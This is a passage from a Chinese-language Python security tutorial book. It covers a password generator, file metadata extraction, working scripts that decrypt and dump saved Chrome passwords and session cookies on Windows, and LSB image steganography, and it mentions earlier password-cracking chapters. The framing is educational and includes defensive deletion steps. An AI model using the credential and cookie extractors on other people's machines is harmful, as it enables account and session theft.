  -o OUTPUT_FILE, --output-file OUTPUT_FILE
```

有很多内容需要介绍，从 `--total-length` 或 `-t` 参数开始：

```bash
$ python password_generator.py --total-length 12
uQPxL'bkBV>
```

这生成了一个长度为 12 的密码，包含所有可能的字符。好的，让我们生成 5 个不同的密码：

```bash
$ python password_generator.py --total-length 12 --amount 10
&8I-%5r>2&W
&k&DW=/se-I
?M&,Q!YZF:
Ltv*?m#.VT
JO%dKrb9w6
```

太棒了！让我们生成一个包含五个小写字符、两个大写字符、三个数字和一个特殊字符的密码，总共 11 个字符：

```bash
$ python password_generator.py -l 5 -u 2 -n 3 -s 1
1^n3GqxoiS3
```

好的，根据相同的规则生成五个不同的密码：

```bash
$ python password_generator.py -l 5 -u 2 -n 3 -s 1 -a 5
Xs7iM%x2ia
2ap6xTC0n3
.c|Rx2dDf7
8xxc11=joz
GsO5Uxi^fG
914gi
```

太好了！我们还可以生成 6 位数字的随机 PIN 码：

```bash
$ python password_generator.py -n 6 -a 5
743582
810063
627433
801039
118201
```

添加四个大写字符并保存到名为 `keys.txt` 的文件中：

```bash
$ python password_generator.py -n 6 -u 4 -a 5 --output-file keys.txt
75A7K66G2HH33
DPK16587443RO
VD928U2HS2R9
22T0Q2ET2842
```

当前工作目录中将出现一个新的 `keys.txt` 文件，其中包含这些密码。你可以生成尽可能多的密码，例如 5000：

```bash
$ python password_generator.py -n 6 -u 4 -a 5000 --output-file keys.txt
```

太好了！你已经成功使用 Python 代码创建了密码生成器！看看你如何为此程序添加更多功能。

对于长列表，你不想将结果打印到控制台，因此你可以省略代码的最后一行，该行将生成的密码打印到控制台。

## 章节总结

恭喜！你现在知道如何在 Python 中构建密码破解器及其基本功能。在本章中，我们首先破解了 ZIP 和 PDF 文件的密码。之后，我们构建了用于在线破解 SSH 和 FTP 服务器的脚本。

在下一章中，我们将使用 Python 进行取证调查。

# 第 4 章：取证调查

取证调查是收集有关犯罪或事故证据的实践。在本章中，我们将使用 Python 进行数字取证分析。

首先，我们从 PDF 文档、图像、视频和音频文件中提取元数据。接下来，我们利用 Python 从 Chrome 浏览器中提取密码和 cookie。

之后，我们将构建一个 Python 程序，将数据隐藏在图像中。然后我们考虑更改我们的 MAC 地址以防止路由器阻止你的计算机。

最后，我们了解如何使用 Python 在 Windows 和基于 Unix 的机器上提取保存的 Wi-Fi 密码。

## 从文件中提取元数据

在此代码中，我们将构建一个程序，根据用户提供的文件扩展名打印 PDF 文档、视频、音频和图像文件的元数据。

### 提取 PDF 元数据

PDF 中的元数据是有关 PDF 文档的有价值信息。它包括文档的标题、作者、最后修改日期、创建日期、主题等等。一些 PDF 文件比其他文件包含更多信息，在本节中，你将学习如何在 Python 中提取 PDF 元数据。

Python 中有很多库和实用程序可以完成相同的事情，但我喜欢使用 `pikepdf`，因为它是一个活跃且维护良好的库。让我们安装它：

```bash
$ pip install pikepdf
```

如上一章所述，`pikepdf` 是围绕 C++ QPDF 库的 Pythonic 包装器。让我们将其导入到我们的脚本中：

```python
import sys, pikepdf
```

我们还将使用 `sys` 模块从命令行参数中获取文件名。

现在让我们创建一个函数，该函数接受 PDF 文档文件名作为参数，并将 PDF 元数据作为 Python 字典返回：

```python
def get_pdf_metadata(pdf_file):
    # read the pdf file
    pdf = pikepdf.Pdf.open(pdf_file)
    # .docinfo attribute contains all the metadata of
    # the PDF document
    return dict(pdf.docinfo)
```

输出：

```python
{'/Author': '',
 '/CreationDate': 'D:20190528000751Z',
 '/Creator': 'LaTeX with hyperref package',
 '/Keywords': '',
 '/ModDate': 'D:20190528000751Z',
 '/PTEX.Fullbanner': 'This is pdfTeX, Version 3.14159265-2.6-1.40.17 (TeX Live 2016) kpathsea version 6.2.2',
 '/Producer': 'pdfTeX-1.40.17',
 '/Subject': '',
 '/Title': '',
 '/Trapped': '/False'}
```

我们知道最后修改日期和创建日期；我们还看到了用于生成此文档的程序，即 `pdfTeX`。

请注意，`/ModDate` 和 `/CreationDate` 分别是 PDF 日期时间格式中的最后修改日期和创建日期。如果你想将此格式转换为 Python `datetime` 格式，可以查看此 StackOverflow 答案。

### 提取图像元数据

在本节中，你将学习如何使用 Pillow 库提取图像中的有用元数据。

数码相机、智能手机和扫描仪等设备使用 EXIF 标准来保存图像或音频文件。此标准包含许多有价值的标签可供提取，这对于取证调查非常有用，例如设备的制造商和型号、图像创建的确切日期和时间，甚至某些设备上的 GPS 信息。

请注意，有免费工具可以提取元数据，例如 Linux 上的 ImageMagick 或 ExifTool。同样，此代码的目标是使用 Python 提取元数据。

要开始，你需要安装 Pillow 库：

```bash
$ pip install Pillow
```

打开一个新的 Python 文件并继续：

```python
from PIL import Image
from PIL.ExifTags import TAGS
```

现在这仅适用于 JPEG 图像文件，获取你拍摄的任何图像并使用此代码进行测试（如果你想尝试我的图像，你可以在此链接中找到它）。

让我们创建负责提取图像元数据的整个函数：

```python
def get_image_metadata(image_file):
    # read the image data using PIL
    image = Image.open(image_file)
    # extract other basic metadata
    info_dict = {
        "Filename": image.filename,
        "Image Size": image.size,
        "Image Height": image.height,
        "Image Width": image.width,
        "Image Format": image.format,
        "Image Mode": image.mode,
        "Image is Animated": getattr(image, "is_animated", False),
        "Frames in Image": getattr(image, "n_frames", 1)
    }

    # extract EXIF data
    exifdata = image.getexif()

    # iterating over all EXIF data fields
    for tag_id in exifdata:
        # get the tag name, instead of human unreadable tag id
        tag = TAGS.get(tag_id, tag_id)
        data = exifdata.get(tag_id)
        # decode bytes
        if isinstance(data, bytes):
            data = data.decode()
        # print(f"{tag:25}: {data}")
        info_dict[tag] = data
    return info_dict
```

我们使用 `Image.open()` 方法加载图像。在调用 `getexif()` 函数之前，Pillow 库在图像对象上有属性，例如 `size`、`width` 和 `height`。

`exifdata` 变量的问题在于字段名称只是 ID，而不是人类可读的字段名称；这就是为什么我们需要 `PIL.ExifTags` 模块中的 `TAGS` 字典，它将每个标签 ID 映射到人类可读的文本。这就是我们在 `for` 循环中所做的。

### 提取视频元数据

有许多原因你想在 Python 应用程序中包含视频或任何媒体文件的元数据。视频元数据是有关视频文件的所有可用信息，例如专辑、曲目、标题和作曲者，或技术元数据，例如宽度、高度、编解码器类型、fps、持续时间等等。

在本节中，我们将创建另一个函数，使用 FFmpeg 和 tinytag 库从视频和音频文件中提取元数据。让我们安装它们：

```bash
$ pip install ffmpeg-python tinytag
```

有很多 FFmpeg 的 Python 包装器。然而，`ffmpeg-python` 对于简单和复杂的用法都运行良好。

以下是负责提取元数据的函数：

```python
def get_media_metadata(media_file):
    # uses ffprobe command to extract all possible metadata from media file
    ffmpeg_data = ffmpeg.probe(media_file)["streams"]
    tt_data = TinyTag.get(media_file).as_dict()
    # add both data to a single dict
    return {**tt_data, **ffmpeg_data}
```

`ffmpeg.probe()` 方法在底层使用 `ffprobe` 命令，该命令提取技术元数据，例如持续时间、宽度、通道等等。

`TinyTag.get()` 返回一个包含有关专辑、曲目、作曲者等的音乐/视频元数据的对象。

现在，我们有三个函数用于 PDF 文档、图像和视频/音频。让我们制作根据传递的文件扩展名调用哪个函数的代码：

```python
if __name__ == "__main__":
    file = sys.argv[1]
    if file.endswith(".pdf"):
        pprint(get_pdf_metadata(file))
    elif file.endswith(".jpg"):
        pprint(get_image_metadata(file))
    else:
        pprint(get_media_metadata(file))
```

如果通过命令行参数传递的文件扩展名以 `.pdf` 结尾，它肯定是 PDF 文档。JPEG 文件也是如此。

在 `else` 语句中，我们调用 `get_media_metadata()` 函数，因为它支持多种扩展名，例如 MP3、MP4 和许多其他媒体扩展名。

## 运行代码

首先，让我们尝试使用 PDF 文档：

```bash
$ python metadata.py bert-paper.pdf
{'/Title': pikepdf.String(""),
 '/ModDate': pikepdf.String("D:20190528000751Z"),
 '/Keywords': pikepdf.String(""),
 '/PTEX.Fullbanner': pikepdf.String("This is pdfTeX, Version 3.14159265-2.6-1.40.17 (TeX Live 2016) kpathsea version 6.2.2"),
 '/Producer': pikepdf.String("pdfTeX-1.40.17"),
 '/CreationDate': pikepdf.String("D:20190528000751Z"),
 '/Creator': pikepdf.String("LaTeX with hyperref package"),
 '/Trapped': pikepdf.Name("/False"),
 '/Author': pikepdf.String(""),
 '/Subject': pikepdf.String("")}
```

每个文档都有其元数据，有些包含的比其他文档多。

现在让我们尝试使用音频文件：

```bash
$ python metadata.py Eurielle_Carry_Me.mp3
{ 'album': 'Carry Me',
  'albumartist': 'Eurielle',
  'artist': 'Eurielle',
  'audio_offset': 4267,
  'avg_frame_rate': '0/0',
  'bit_rate': '128000',
  'bitrate': 128.0,
  'bits_per_sample': 0,
  'channel_layout': 'stereo',
  'channels': 2,
  'codec_long_name': 'MP3 (MPEG audio layer 3)',
  'codec_name': 'mp3',
  'codec_tag': '0x0000',
  'codec_tag_string': '[0][0][0][0]',
  'codec_time_base': '1/44100',
  'codec_type': 'audio',
  'comment': None,
  'composer': None,
  'disc': '1',
  'disc_total': None,
  'disposition': { 'attached_pic': 0,
                   'clean_effects': 0,
                   'comment': 0,
                   'default': 0,
                   'dub': 0,
                   'forced': 0,
                   'hearing_impaired': 0,
                   'karaoke': 0,
                   'lyrics': 0,
                   'original': 0,
                   'timed_thumbnails': 0,
                   'visual_impaired': 0},
  'duration': '277.838367',
  'duration_ts': 3920855040,
  'extra': {},
  'filesize': 4445830,
  'genre': None,
  'index': 0,
  'r_frame_rate': '0/0',
  'sample_fmt': 'fltp',
  'sample_rate': '44100',
  'samplerate': 44100,
  'side_data_list': [{ 'side_data_type': 'Replay Gain'}],
  'start_pts': 353600,
  'start_time': '0.025057',
  'tags': { 'encoder': 'LAME3.99r'},
  'time_base': '1/14112000',
  'title': 'Carry Me',
  'track': '1',
  'track_total': None,
  'year': '2014' }
```

太棒了！以下是我的手机拍摄的一张图像的执行结果：

```bash
$ python metadata.py image.jpg
{'DateTime': '2016:11:10 19:33:22',
 'ExifOffset': 226,
 'Filename': 'image.jpg',
 'Frames in Image': 1,
 'Image Format': 'JPEG',
 'Image Height': 2988,
 'Image Mode': 'RGB',
 'Image Size': (5312, 2988),
 'Image Width': 5312,
 'Image is Animated': False,
 'ImageLength': 2988,
 'ImageWidth': 5312,
 'Make': 'samsung',
 'Model': 'SM-G920F',
 'Orientation': 1,
 'ResolutionUnit': 2,
 'Software': 'G920FXXS4DPI4',
 'XResolution': 72.0,
 'YCbCrPositioning': 1,
 'YResolution': 72.0}
```

一堆有用的东西。通过快速搜索 `Model`，我得出结论，这张图像是由三星 Galaxy S6 拍摄的，在其他设备拍摄的图像上运行此操作，你将看到不同的（也许更多的）字段。

你始终可以通过此链接或此 GitHub 存储库访问整本书的文件。

## 从 Chrome 中提取密码

提取最流行浏览器中保存的密码是取证中的一项便捷任务，因为 Chrome 将密码本地保存在 SQLite 数据库中。但是，手动执行此操作可能非常耗时。

由于 Chrome 将大量浏览数据本地保存在磁盘上，在本书的这一部分，我们将编写 Python 代码来提取 Windows 机器上 Chrome 中保存的密码；我们还将制作一个快速脚本来保护自己免受此类攻击。

要开始，让我们安装所需的库：

```bash
$ pip install pycryptodome pypiwin32
```

打开一个名为 `chromepass.py` 的新 Python 文件，并导入必要的模块：

```python
import os
import json, base64, sqlite3, win32crypt, shutil, sys
from Crypto.Cipher import AES
from datetime import datetime, timedelta
```

在直接提取 Chrome 密码之前，我们需要定义一些有用的函数，这些函数将帮助我们在主函数中：

```python
def get_chrome_datetime(chromedate):
    """Return a `datetime.datetime` object from a chrome format datetime
    Since `chromedate` is formatted as the number of microseconds since January, 1601"""
    return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
    local_state = json.loads(local_state)
    # decode the encryption key from Base64
    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    # remove DPAPI str
    key = key[5:]
    # return decrypted key that was originally encrypted
    # using a session key derived from current user's logon credentials
    # doc: http://timgolden.me.uk/pywin32-docs/win32crypt.html
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_password(password, key):
    try:
        # get the initialization vector
        iv = password[3:15]
        password = password[15:]
        # generate cipher
        cipher = AES.new(key, AES.MODE_GCM, iv)
        # decrypt password
        return cipher.decrypt(password)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(password, None, None, None, 0)[1])
        except:
            # not supported
            return ""
```

`get_chrome_datetime()` 函数负责将 chrome 日期格式转换为人类可读的日期时间格式。

`get_encryption_key()` 函数提取并解码用于加密密码的 AES 密钥。它作为 JSON 文件存储在 `%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Local State` 路径中。

`decrypt_password()` 接受加密的密码和 AES 密钥作为参数，并返回密码的解密版本。

以下是主函数：

```python
def main(output_file):
    # get the AES key
    key = get_encryption_key()
    # local sqlite Chrome database path
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                           "Google", "Chrome", "User Data", "default", "Login Data")
    # copy the file to another location
    # as the database will be locked if chrome is currently running
    filename = "ChromeData.db"
    shutil.copyfile(db_path, filename)
    # connect to the database
    db = sqlite3.connect(filename)
    cursor = db.cursor()
    # `logins` table has the data we need
    cursor.execute("select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created")
    # iterate over all rows
    for row in cursor.fetchall():
        origin_url = row[0]
        action_url = row[1]
        username = row[2]
        password = decrypt_password(row[3], key)
        date_created = row[4]
        date_last_used = row[5]
        if username or password:
            with open(output_file) as f:
                print(f"Origin URL: {origin_url}", file=f)
                print(f"Action URL: {action_url}", file=f)
                print(f"Username: {username}", file=f)
                print(f"Password: {password}", file=f)
        else:
            continue
        if date_created != 86400000000 and date_created:
            print(f"Creation date: {str(get_chrome_datetime(date_created))}", file=f)
        if date_last_used != 86400000000 and date_last_used:
            print(f"Last Used: {str(get_chrome_datetime(date_last_used))}", file=f)
        print("=" * 50, file=f)
    cursor.close()
    db.close()
    try:
        # try to remove the copied db file
        os.remove(filename)
    except:
        pass
```

首先，我们使用之前定义的 `get_encryption_key()` 函数获取加密密钥。之后，我们将包含保存密码的 SQLite 数据库（位于 `%USERPROFILE%\AppData\Local\Google\Chrome\User Data\default\Login Data`）复制到当前目录并连接到它；这是因为当 Chrome 当前正在运行时，原始数据库文件将被锁定。

之后，我们对 `logins` 表进行选择查询，并遍历所有登录行；我们还解密每个密码，并将 `date_created` 和 `date_last_used` 日期时间重新格式化为更人类可读的格式。

最后，我们将凭据写入文件，并从当前目录中删除数据库副本。

让我们调用主函数并传递输出文件：

```python
if __name__ == "__main__":
    output_file = sys.argv[1]
    main(output_file)
```

太好了，我们完成了。让我们运行它：

```bash
$ python chromepass.py credentials.txt
```

输出文件应包含类似以下文本的内容（显然，我分享的是假凭据）：

```
Origin URL: https://accounts.google.com/SignUp
Action URL: ttps://accounts.google.com/SignUp
Username: email@gmail.com
Password: rU91aQktOuqVzeq
Creation date: 2022-05-25 07:50:41.416711
Last Used: 2022-05-25 07:50:41.416711
==================================================
Origin URL: https://cutt.ly/register
Action URL: https://cutt.ly/register
Username: email@example.com
Password: AfE9P2o5f5U
Creation date: 2022-07-13 08:31:25.142499
Last Used: 2022-07-13 09:46:24.375584
==================================================
```

这些是我们在 Chrome 浏览器中保存的密码！现在你意识到你的机器中有许多敏感信息，并且可以使用像这样的脚本轻松读取。

### 保护我们自己

正如你所看到的，Chrome 中保存的密码留在你的计算机上是非常危险的。任何人都可以提取你在 Chrome 中保存的所有密码。我们如何保护自己免受此类恶意脚本的侵害？最简单的方法之一是编写一个脚本来访问该数据库并从 `logins` 表中删除所有行：

```python
import sqlite3, os

db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                       "Google", "Chrome", "User Data", "default", "Login Data")
db = sqlite3.connect(db_path)
cursor = db.cursor()
# `logins` table has the data we need
cursor.execute("select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created")
n_logins = len(cursor.fetchall())
print(f"Deleting a total of {n_logins} logins...")
cursor.execute("delete from logins")
cursor.connection.commit()
```

你需要关闭 Chrome 浏览器，然后运行脚本。以下是我的输出：

```
Deleting a total of 204 logins...
```

当你再次打开 Chrome 时，你会注意到登录表单上的自动完成功能不再存在。运行第一个脚本，你会看到它没有输出任何内容，所以我们已经成功地保护了自己！

因此，作为建议，你首先运行密码提取器以查看保存在你的机器上的密码，然后为了保护自己，你运行上述代码来删除它们。

请注意，本节仅讨论了 `Login Data` 文件，该文件包含登录凭据。我邀请你进一步探索同一目录。例如，有一个 `History` 文件，其中包含所有访问过的 URL 和关键字搜索以及一堆其他元数据。还有 `Cookies`、`Media History`、`Preferences`、`QuotaManager`、`Reporting and NEL`、`Shortcuts`、`Top Sites` 和 `Web Data`。

这些都是你可以访问的 SQLite 数据库。确保你制作数据库的副本，然后打开它，这样你就不会在每次想要访问它时关闭 Chrome。

在下一节中，我们将使用 `Cookies` 文件来提取 Chrome 浏览器中所有可用的 cookie。

## 从 Chrome 中提取 Cookie

本节将教你如何在 Windows 机器上使用 Python 提取 Chrome cookie 并解密它们。

要开始，所需的库与 Chrome 密码提取器相同。如果尚未安装，请安装它们：

```bash
$ pip install pycryptodome pypiwin32
```

打开一个名为 `chrome_cookie.py` 的新 Python 文件，并导入必要的模块：

```python
import os, json, base64, sqlite3, shutil, win32crypt, sys
from datetime import datetime, timedelta
import win32crypt  # pip install pypiwin32
from Crypto.Cipher import AES  # pip install pycryptodome
```

以下是我们在密码提取器部分之前看到的两个方便的函数；它们有助于我们稍后提取 cookie：

```python
def get_chrome_datetime(chromedate):
    """Return a `datetime.datetime` object from a chrome format datetime
    Since `chromedate` is formatted as the number of microseconds since January, 1601"""
    if chromedate != 86400000000 and chromedate:
        try:
            return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)
        except Exception as e:
            print(f"Error: {e}, chromedate: {chromedate}")
            return chromedate
    else:
        return ""

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
    local_state = json.loads(local_state)
    # decode the encryption key from Base64
    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    # remove 'DPAPI' str
    key = key[5:]
    # return decrypted key that was originally encrypted
    # using a session key derived from current user's logon credentials
    # doc: http://timgolden.me.uk/pywin32-docs/win32crypt.html
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
```

与我们之前看到的 `decrypt_password()` 相同，以下函数是一个克隆：

```python
def decrypt_data(data, key):
    try:
        # get the initialization vector
        iv = data[3:15]
        data = data[15:]
        # generate cipher
        cipher = AES.new(key, AES.MODE_GCM, iv)
        # decrypt password
        return cipher.decrypt(data)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(data, None, None, None, 0)[1])
        except:
            # not supported
            return ""
```

上述函数接受 `data` 和 AES 密钥作为参数，并使用密钥解密数据以返回它。

现在我们有了所需的一切，让我们深入研究主函数：

```python
def main(output_file):
    # local sqlite Chrome cookie database path
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                           "Google", "Chrome", "User Data", "Default", "Network", "Cookies")
    # copy the file to current directory
    # as the database will be locked if chrome is currently open
    filename = "Cookies.db"
    if not os.path.isfile(filename):
        # copy file when does not exist in the current directory
        shutil.copyfile(db_path, filename)
```

包含 cookie 数据的文件位于 `db_path` 变量中定义的位置。我们需要将其复制到当前目录，因为当 Chrome 浏览器打开时，数据库将被锁定。

连接到 SQLite 数据库：

```python
    # connect to the database
    db = sqlite3.connect(filename)
    # ignore decoding errors
    db.text_factory = lambda b: b.decode(errors="ignore")
    cursor = db.cursor()
    # get the cookies from `cookies` table
    cursor.execute("""
        SELECT host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value
        FROM cookies""")
    # you can also search by domain, e.g thepythoncode.com
    # cursor.execute("""
    # SELECT host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value
    # FROM cookies
    # WHERE host_key like '%thepythoncode.com%'""")
```

连接到数据库后，我们忽略解码错误（以防万一）；然后我们使用 `cursor.execute()` 函数查询 `cookies` 表，以获取此文件中存储的所有 cookie。你可以按域名过滤 cookie，如注释代码所示。

现在让我们获取 AES 密钥并遍历 cookie 表的行并解密所有加密数据：

```python
    # get the AES key
    key = get_encryption_key()
    for host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value in cursor.fetchall():
        if not value:
            decrypted_value = decrypt_data(encrypted_value, key)
        else:
            # already decrypted
            decrypted_value = value
        with open(output_file) as f:
            print(f"""
            Host: {host_key}
            Cookie name: {name}
            Cookie value (decrypted): {decrypted_value}
            Creation datetime (UTC): {get_chrome_datetime(creation_utc)}
            Last access datetime (UTC): {get_chrome_datetime(last_access_utc)}
            Expires datetime (UTC): {get_chrome_datetime(expires_utc)}
            ===============================================================""", file=f)
        # update the cookies table with the decrypted value
        # and make session cookie persistent
        cursor.execute("""
            UPDATE cookies SET value = ?, has_expires = 1, expires_utc = 99999999999999999, is_persistent = 1, is_secure = 0
            WHERE host_key = ?
            AND name = ?""", (decrypted_value, host_key, name))
        # commit changes
        db.commit()
    # close connection
    db.close()
    try:
        # try to remove the copied db file
        os.remove(filename)
    except:
        pass
```

我们使用之前定义的 `decrypt_data()` 函数来解密 `encrypted_value` 列；我们打印结果并将 `value` 列设置为解密的数据。我们还通过将 `is_persistent` 设置为 1 和 `is_secure` 设置为 0 来使 cookie 持久化，以指示它不再加密。

最后，让我们调用主函数：

```python
if __name__ == "__main__":
    output_file = sys.argv[1]
    main(output_file)
```

让我们执行脚本：

```bash
$ python chrome_cookie.py cookies.txt
```

它将打印 Chrome 浏览器中存储的所有 cookie，包括加密的 cookie。以下是写入 `cookies.txt` 文件的结果示例：

```
    ===============================================================
    Host: www.example.com
    Cookie name: _fakecookiename
    Cookie value (decrypted): jLzIxkuEGJbygTHWAsNQRXUaieDFplZP
    Creation datetime (UTC): 2021-01-16 04:52:35.794367
    Last access datetime (UTC): 2021-03-21 10:05:41.312598
    Expires datetime (UTC): 2022-03-21 09:55:48.758558
    ===============================================================
...
```

太好了，现在你知道如何提取你的 Chrome cookie 并在 Python 中使用它们。

为了保护自己，我们可以清除 Chrome 浏览器中的所有 cookie，或者在原始 `Cookies` 文件中使用 SQL 中的 `DELETE` 命令来删除 cookie，就像我们在密码提取器代码中所做的那样。

另一个替代解决方案是使用隐身模式。在这种情况下，Chrome 浏览器不会保存浏览历史记录、cookie、网站数据或任何其他用户信息。

值得注意的是，如果你想直接在 Python 中使用你的 cookie，而不是像我们这里那样提取它们，有一个令人难以置信的库可以帮助你做到这一点。在这里查看。

## 在图像中隐藏数据

在本书的这一部分，你将学习如何使用 OpenCV 和 NumPy 库在 Python 中将数据隐藏到图像中。它被称为隐写术。

### 什么是隐写术？

隐写术是将文件、消息、图像或视频隐藏在另一个文件、消息、图像或视频中的实践。隐写术一词源自希腊语单词“steganos”（意为隐藏或覆盖）和“graphe”（意为书写）。

黑客经常使用它来将秘密消息或数据隐藏在媒体文件中，例如图像、视频或音频文件。尽管隐写术有许多合法用途，例如水印，但恶意软件程序员也被发现使用它来模糊恶意代码的传输。

我们将编写 Python 代码，使用最低有效位来隐藏数据。

### 什么是最低有效位？

最低有效位（LSB）是一种技术，其中每个像素的最后一位被修改并替换为数据位。它仅适用于无损压缩图像，这意味着文件以压缩格式存储。然而，这种压缩不会导致数据丢失或修改。PNG、TIFF 和 BMP 是无损压缩图像文件格式的示例。

你可能已经知道，图像由多个像素组成，每个像素包含三个值（红色、绿色和蓝色），范围从 0 到 255。换句话说，它们是 8 位值。例如，值 225 的二进制是 `11100001`，依此类推。

为了简化过程，让我们举一个例子来说明这种技术是如何工作的；假设我想在 4x3 图像中隐藏消息“hi”。以下是示例图像像素值：

```python
[[(225, 12, 99), (155, 2, 50), (99, 51, 15), (15, 55, 22)],
 [(155, 61, 87), (63, 30, 17), (1, 55, 19), (99, 81, 66)],
 [(219, 77, 91), (69, 39, 50), (18, 200, 33), (25, 54, 190)]]
```

通过查看 ASCII 表，我们可以将“hi”消息转换为十进制值，然后转换为二进制：

```
0110100 0110101
```

现在，我们逐个遍历像素值；将它们转换为二进制后，我们按顺序将每个最低有效位替换为该消息位。225 是 `11100001`；我们替换最后一位（突出显示），右边的位（1）替换为第一个数据位（0），结果为 `11100000`，这意味着它现在是 224。

之后，我们转到下一个值，即 12，二进制为 `00001100`，并将最后一位替换为下一个数据位（1），依此类推，直到数据完全编码。

这只会将像素值修改 +1 或 -1，这在视觉上不明显。我们还可以使用 2 个最低有效位，这将使像素值在 -3 到 +3 的范围内变化，或者 3 位变化 -7 到 +7，等等。

以下是结果像素值（你可以自己检查）：

```python
[[(224, 13, 99), (154, 3, 50), (98, 50, 15), (15, 54, 23)],
 [(154, 61, 87), (63, 30, 17), (1, 55, 19), (99, 81, 66)],
 [(219, 77, 91), (69, 39, 50), (18, 200, 33), (25, 54, 190)]]
```

你还可以使用三个或四个最低有效位，当你想要隐藏的数据有点大，并且如果你只使用最低有效位，它将无法放入图像中。在我们创建的代码中，我们将添加一个选项来使用我们想要的任意数量的位。

### 开始

现在我们了解了我们将使用的技术，让我们深入研究 Python 实现。我们将使用 OpenCV 来操作图像；你可以使用任何你想要的图像库（例如 PIL）。让我们与 NumPy 一起安装它：

```bash
$ pip install opencv-python numpy
```

打开一个名为 `steganography.py` 的新 Python 文件并继续：

```python
import cv2, os
import numpy as np
```

让我们从实现一个将任何类型的数据转换为二进制的函数开始，我们将在编码和解码阶段使用它将秘密数据和像素值转换为二进制：

```python
def to_bin(data):
    """Convert `data` to binary format as string"""
    if isinstance(data, str):
        return ''.join([format(ord(i), "08b") for i in data])
    elif isinstance(data, bytes) or isinstance(data, np.ndarray):
        return [format(i, "08b") for i in data]
    elif isinstance(data, int) or isinstance(data, np.uint8):
        return format(data, "08b")
    else:
        raise TypeError("Type not supported.")
```

### 将数据编码到图像中

以下函数将负责将文本数据隐藏在图像中：

```python
def encode(image_name, secret_data, n_bits=2):
    # read the image
    image = cv2.imread(image_name)
    # maximum bytes to encode
    n_bytes = image.shape[0] * image.shape[1] * 3 * n_bits // 8
    print("[*] Maximum bytes to encode:", n_bytes)
    print("[*] Data size:", len(secret_data))
    if len(secret_data) > n_bytes:
        raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
    print("[*] Encoding data...")
    # add stopping criteria
    if isinstance(secret_data, str):
        secret_data += "====="
    elif isinstance(secret_data, bytes):
        secret_data += b"====="
    data_index = 0
    # convert data to binary
    binary_secret_data = to_bin(secret_data)
    # size of data to hide
    data_len = len(binary_secret_data)
    for bit in range(1, n_bits + 1):
        for row in image:
            for pixel in row:
                # convert RGB values to binary format
                r, g, b = to_bin(pixel)
                # modify the least significant bit only if there is still data to store
                if data_index < data_len:
                    # least significant red pixel bit
                    pixel[0] = int(r[:-bit] + binary_secret_data[data_index], 2)
                    data_index += 1
                if data_index < data_len:
                    # least significant green pixel bit
                    pixel[1] = int(g[:-bit] + binary_secret_data[data_index], 2)
                    data_index += 1
                if data_index < data_len:
                    # least significant blue pixel bit
                    pixel[2] = int(b[:-bit] + binary_secret_data[data_index], 2)
                    data_index += 1
                # if data is encoded, just break out of the loop
                if data_index >= data_len:
                    break
    return image
```

以下是 `encode()` 函数的作用：

1. 使用 `cv2.imread()` 读取图像。
2. 计算可用于编码数据的最大字节数。
3. 检查我们是否可以将所有数据编码到图像中。
4. 添加停止标准，这将是解码器在看到此内容时停止解码的指示器（随意实现更好、更高效的标准）。
5. 最后，它修改每个像素的有效位并将其替换为数据位。

`secret_data` 可以是 `str`（隐藏文本）或 `bytes`（隐藏任何二进制数据，例如文件）。

我们用另一个 `for` 循环包装编码，该循环迭代 `n_bits` 次。默认的 `n_bits` 参数设置为 2，这意味着我们在每个像素的两个最低有效位中编码数据，我们将通过命令行参数传递给此参数。它可以低至 1（它不会编码太多数据）到高至 6，但生成的图像看起来会很嘈杂且不同。

### 从图像中解码数据

现在是解码器函数：

```python
def decode(image_name, n_bits=1, in_bytes=False):
    print("[+] Decoding...")
    # read the image
    image = cv2.imread(image_name)
    binary_data = ""
    for bit in range(1, n_bits + 1):
        for row in image:
            for pixel in row:
                r, g, b = to_bin(pixel)
                binary_data += r[-bit]
                binary_data += g[-bit]
                binary_data += b[-bit]
    # split by 8-bits
    all_bytes = [binary_data[i:i+8] for i in range(0, len(binary_data), 8)]
    # convert from bits to characters
    if in_bytes:
        # if the data we'll decode is binary data,
        # we initialize bytearray instead of string
        decoded_data = bytearray()
        for byte in all_bytes:
            # append the data after converting from binary
            decoded_data.append(int(byte, 2))
            if decoded_data[-5:] == b"=====":
                # exit out of the loop if we find the stopping criteria
                break
    else:
        decoded_data = ""
        for byte in all_bytes:
            decoded_data += chr(int(byte, 2))
            if decoded_data[-5:] == "=====":
                break
    return decoded_data[:-5]
```

我们读取图像，然后读取每个图像像素上的最低 `n_bits` 有效位。之后，我们继续解码，直到看到我们在编码期间使用的停止标准。

我们添加了 `in_bytes` 布尔参数来指示它是否是二进制数据。如果是，我们使用 `bytearray()` 而不是常规字符串来构建解码后的数据。

接下来，我们使用 `argparse` 模块解析要传递给 `encode()` 和 `decode()` 函数的命令行参数：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Steganography encoder/decoder, this Python scripts encode data within images.")
    parser.add_argument("-t", "--text", help="The text data to encode into the image, this only should be specified for encoding")
    parser.add_argument("-f", "--file", help="The file to hide into the image, this only should be specified while encoding")
    parser.add_argument("-e", "--encode", help="Encode the following image")
